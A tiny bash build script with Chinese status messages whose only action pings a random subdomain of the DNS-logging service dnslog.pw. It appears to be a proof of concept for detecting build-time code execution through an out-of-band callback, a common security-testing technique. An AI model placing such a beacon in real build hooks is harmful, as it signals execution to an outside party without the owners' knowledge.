# build.sh
#!/bin/bash
echo "[*] 构建任务被触发，正在执行 ping..."
ping -c 4 r51a6dwh.dnslog.pw > ping_result.txt
echo "[*] ping 执行完毕，结果保存在 ping_result.txt"
